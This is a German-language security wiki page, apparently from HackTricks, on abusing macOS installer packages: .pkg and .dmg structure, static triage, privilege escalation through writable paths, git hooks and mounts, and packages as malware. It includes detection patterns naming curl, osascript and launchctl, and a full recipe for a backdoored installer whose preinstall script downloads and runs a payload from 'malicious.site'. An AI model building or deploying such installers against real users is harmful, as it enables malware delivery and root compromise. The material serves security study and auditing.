# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Missbrauch von macOS-Installationsprogrammen

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Grundlegende Informationen zu PKG-Dateien

Ein **Installationspaket** für macOS (auch als `.pkg`-Datei bekannt) ist ein Dateiformat, das macOS zur **Verteilung von Software** verwendet. Diese Dateien sind wie eine **Box, die alles enthält, was eine Software** benötigt, um korrekt installiert zu werden und zu funktionieren.

Die Paketdatei selbst ist ein Archiv mit einer **Hierarchie von Dateien und Verzeichnissen, die auf dem Zielcomputer installiert werden** . Sie kann auch **Skripte** enthalten, die vor und nach der Installation Aufgaben ausführen, etwa Konfigurationsdateien einrichten oder alte Softwareversionen entfernen.

### <span class="translation-source-anchor" id="package-structure"></span>Paketstruktur

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)**: Anpassungen (Titel, Begrüßungstext …) sowie Skript- und Installationsprüfungen
- **PackageInfo (xml)**: Informationen, Installationsanforderungen, Installationsort und Pfade zu auszuführenden Skripten
- **Bill of materials (bom)**: Liste der zu installierenden, zu aktualisierenden oder zu entfernenden Dateien samt Dateiberechtigungen
- **Payload (gzip-komprimiertes CPIO-Archiv)**: Dateien, die am in PackageInfo angegebenen `install-location` installiert werden
- **Skripte (gzip-komprimiertes CPIO-Archiv)**: Vor- und Nachinstallationsskripte sowie weitere Ressourcen, die zur Ausführung in ein temporäres Verzeichnis extrahiert werden.

### <span class="translation-source-anchor" id="decompress"></span>Dekomprimieren

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Um den Inhalt des Installationsprogramms anzuzeigen, ohne es manuell dekomprimieren zu müssen, können Sie auch das kostenlose Tool [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/) verwenden.

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Schnelle Schritte zur statischen Analyse

Wenn Sie die Datei analysieren möchten, sollten Sie das Paket zunächst möglichst **nicht mit `Installer.app` öffnen**. Einige Pakete können Code ausführen, sobald Installer sie öffnet (zum Beispiel über `system.run()` oder Installer-Plug-ins). Daher ist das Extrahieren ohne Internetverbindung meist der sicherere erste Schritt.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Grundlegende Informationen zu DMG-Dateien

DMG-Dateien, auch Apple-Disk-Images genannt, sind ein von Apples macOS verwendetes Dateiformat für Disk-Images. Eine DMG-Datei ist im Wesentlichen ein **einbindbares Disk-Image** (sie enthält ihr eigenes Dateisystem), das rohe Blockdaten enthält, die typischerweise komprimiert und manchmal verschlüsselt sind. Wenn Sie eine DMG-Datei öffnen, **bindet macOS sie wie ein physisches Laufwerk ein**, sodass Sie auf ihren Inhalt zugreifen können.

> [!CAUTION]
> Beachten Sie, dass **`.dmg`** -Installationsprogramme **so viele Formate unterstützen** , dass in der Vergangenheit einige davon, die Sicherheitslücken aufwiesen, missbraucht wurden, um **Kernel-Code auszuführen**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Struktur eines Disk-Images

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

Die Hierarchie einer DMG-Datei kann je nach Inhalt variieren. Bei Anwendungs-DMGs sieht sie jedoch üblicherweise wie folgt aus:

- Oberste Ebene: Dies ist das Stammverzeichnis des Disk-Images. Es enthält häufig die Anwendung und möglicherweise einen Link zum Ordner „Programme“.
  - Anwendung (.app): Dies ist die eigentliche Anwendung. Unter macOS ist eine Anwendung typischerweise ein Paket, das aus vielen einzelnen Dateien und Ordnern besteht.
  - Link zum Ordner „Programme“: Dies ist eine Verknüpfung zum Ordner „Programme“ unter macOS. Sie erleichtert die Installation der Anwendung. Sie können die .app-Datei auf diese Verknüpfung ziehen, um die App zu installieren.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Rechteausweitung durch Missbrauch von Paketen

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Ausführung aus öffentlichen Verzeichnissen

Wenn ein Vor- oder Nachinstallationsskript eine Datei wie **`/var/tmp/Installerutil`** ausführt und ein Angreifer diese Datei ersetzen kann, kann er seine Rechte ausweiten, wenn das Installationsprogramm sie aufruft. Die zitierten Vorträge und Anleitungen zeigen Varianten dieses unsicheren Musters mit externen Skripten.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Dies ist eine [öffentliche Funktion](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg), die von mehreren Installations- und Aktualisierungsprogrammen aufgerufen wird, um **etwas als Root auszuführen**. Diese Funktion akzeptiert als Parameter den **Pfad** der **Datei** , die **ausgeführt** werden soll. Wenn ein Angreifer diese Datei jedoch **ändern** könnte, könnte er ihre Ausführung mit Root-Rechten **missbrauchen** , um seine Rechte **auszuweiten**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Weitere Informationen finden Sie in diesem Vortrag: [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Missbrauch von Umgebungsvariablen und Shebangs

Aktuelle Fehler in PackageKit haben gezeigt, dass Installationsskripte oft als **vertrauenswürdiger Root-Code** ausgeführt werden, während sich vom Angreifer kontrollierter Kontext in der Nähe befindet. Achten Sie bei der Prüfung von Herstellerpaketen besonders auf Folgendes:

- Shell-Interpreter wie `#!/bin/zsh` / `#!/bin/bash`
- Aufrufe wie `sudo -u $USER`, `launchctl asuser` oder Logik, die `$USER`, `$HOME`, `PATH`, `TMPDIR` oder relative Pfade als vertrauenswürdig behandelt
- Nicht-Shell-Interpreter, die möglicherweise benutzergesteuerte Initialisierungsdateien oder Bibliotheken laden

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Informationen zum Root-Umgebungsfehler in PackageKit von 2024 (`~/.zshenv` / `~/.bash*`-Übernahme bei vom Benutzer gestarteten Installationen) finden Sie auf [der allgemeinen Seite zur Rechteausweitung unter macOS](../macos-privilege-escalation.md). Wenn das Paket **von Apple signiert** ist, kann derselbe Skriptfehler auch für **SIP/TCC relevant** werden, da `system_installd` möglicherweise `com.apple.rootless.install.heritable` mitführt; siehe [die SIP-Seite](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Zustandsbehaftete Eingaben und implizite Rückrufe

Beschränken Sie die Prüfung nicht auf offensichtliche Befehlsinjektionen. Ein mit Root-Rechten ausgeführtes `preinstall`/`postinstall` kann eine Vertrauensgrenze überschreiten, wenn es **bereits vor der Installation vorhandene Zustände** nutzt: vorhersagbare Dateien in `/tmp` oder `/var/tmp`, einen vorhandenen, für Benutzer beschreibbaren Installationsbaum, Konfigurationsdateien, Repository-Metadaten oder einen Benutzernamen, der später an `chown` übergeben wird.<sup>[[9]](#references)[[10]](#references)</sup>

Zwei aktuelle Fehler im Homebrew-Installationsprogramm veranschaulichen wiederverwendbare Varianten:

- **Vom Angreifer festgelegter Eigentümer:** Eine Paketbenutzer-Überschreibung wurde aus der vorhersagbaren Datei `/var/tmp/.homebrew_pkg_user.plist` ausgelesen, ohne Eigentümer, Modus, ACLs, Symlink-Status oder Herkunft zu überprüfen. Ein Benutzer mit geringen Rechten konnte sein eigenes Konto angeben. Ein später mit Root-Rechten ausgeführtes `postinstall` übertrug dann rekursiv den Besitz des Homebrew-Verzeichnisbaums und des Caches auf dieses Konto. Dies war ein Fehler bei der Zuweisung von Rechten, keine Shell-Injektion.<sup>[[9]](#references)</sup>
- **Tool-Callbacks aus einem bestehenden Verzeichnisbaum:** Ein Root-`postinstall`-Skript führte `git checkout` innerhalb einer Installation aus, die absichtlich für ihren regulären Benutzer beschreibbar war. Das Platzieren einer ausführbaren Datei unter `.git/hooks/post-checkout` verwandelte daher ein späteres GUI-/MDM-Paketupgrade in eine Codeausführung mit Root-Rechten. Auf dem Intel-Pfad bewahrte das Zusammenführen des paketierten Verzeichnisses `.git` mit dem vorhandenen Repository außerdem von Angreifern hinzugefügte Hooks auf.<sup>[[10]](#references)</sup>

Die zweite Primitive lässt sich bei einem autorisierten Test leicht nachbilden; ausgelöst wird sie erst, wenn das anfällige privilegierte Installationsprogramm später einen Git-Vorgang ausführt, der Hooks unterstützt.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Entpacken Sie verschachtelte Pakete und ordnen Sie jede vom Angreifer kontrollierte Quelle einem privilegierten Ziel zu. Suchen Sie zusätzlich zur direkten Ausführung nach Parsern, Änderungen der Eigentümerschaft und Tools mit Plug-in- oder Hook-Mechanismen.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Zur Absicherung sollten Sie privilegierte Eingaben in ein Root-eigenes Staging-Verzeichnis verschieben und jeden Pfad unmittelbar vor der Verwendung prüfen (reguläre Datei, erwarteter Eigentümer und Modus, keine unsichere ACL und kein Durchlaufen von Symlinks). Vermeiden Sie es, die Eigentümerschaft rekursiv von einer nicht vertrauenswürdigen Identität aus zu ändern. Wenn Git auf einem bereits vorhandenen Verzeichnisbaum ausgeführt werden muss, unterdrücken Sie Callbacks ausdrücklich (zum Beispiel mit `git -c core.hooksPath=/dev/null ...`) oder ersetzen Sie die Repository-Metadaten atomar, bevor Sie Git aufrufen.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Ausführung durch Mounten

Wenn ein Installationsprogramm in `/tmp/fixedname/bla/bla` schreibt, lässt sich ein Mount mit der Option noowners über `/tmp/fixedname` **erstellen** , sodass Sie während der Installation **beliebige Dateien ändern** und den Installationsprozess missbrauchen können.

Ein Beispiel dafür ist **CVE-2021-26089** , womit ein periodisch ausgeführtes Skript **überschrieben** werden konnte, um Code als Root auszuführen. Weitere Informationen finden Sie im Vortrag: [**OBTS v4.0: „Mount(ain) of Bugs“ – Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>pkg als Malware

### <span class="translation-source-anchor" id="empty-payload"></span>Leere Nutzlast

Es ist möglich, einfach eine **`.pkg`** -Datei mit **Pre- und Postinstallationsskripten** zu erstellen, die abgesehen von der in den Skripten enthaltenen Malware keine echte Nutzlast enthält.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JS in der Distribution-XML

Es ist möglich, **`<script>`** -Tags in die **Distribution-XML** -Datei des Pakets einzufügen. Der darin enthaltene Code wird dann ausgeführt und kann mithilfe von **`system.run`** **Befehle ausführen** ]:

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Bei Distributionspaketen hängt dies in der Regel davon ab, ob die übergeordnete Datei `Distribution` externe Skripte erlaubt, zum Beispiel mit `allow-external-scripts="true"`. Daher reicht es nicht aus, nur `preinstall` / `postinstall` zu überprüfen: Die **Distribution-XML selbst** kann `installation-check`- und `volume-check`-Hooks sowie direkte Ausführungspfade über `system.run()` / `system.runOnce()` enthalten.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Manipuliertes Installationsprogramm

Schädliches Installationsprogramm mit Skript- und JS-Code in dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [DEF CON 27 – Unpacking Pkgs A Look Inside Macos Installer Packages And Common Security Flaws](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0: „The Wild World of macOS Installers“ – Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 – Unpacking Pkgs A Look Inside MacOS Installer Packages](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – macOS-Red-Teaming: Installer-Pakete ausnutzen](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822: Rechteausweitung über macOS PackageKit](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [SIP mit von Apple signierten Paketen umgehen](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0: „Mount(ain) of Bugs“ – Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 – Patrick Wardle – Tod durch 1000 Installer unter macOS, und alles ist kaputt!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [Der macOS-Installer von Homebrew vertraut einer benutzergesteuerten package-user-PLIST-Datei](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Root-Codeausführung über Git-Hooks in einem macOS-PKG-Postinstallationsskript](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
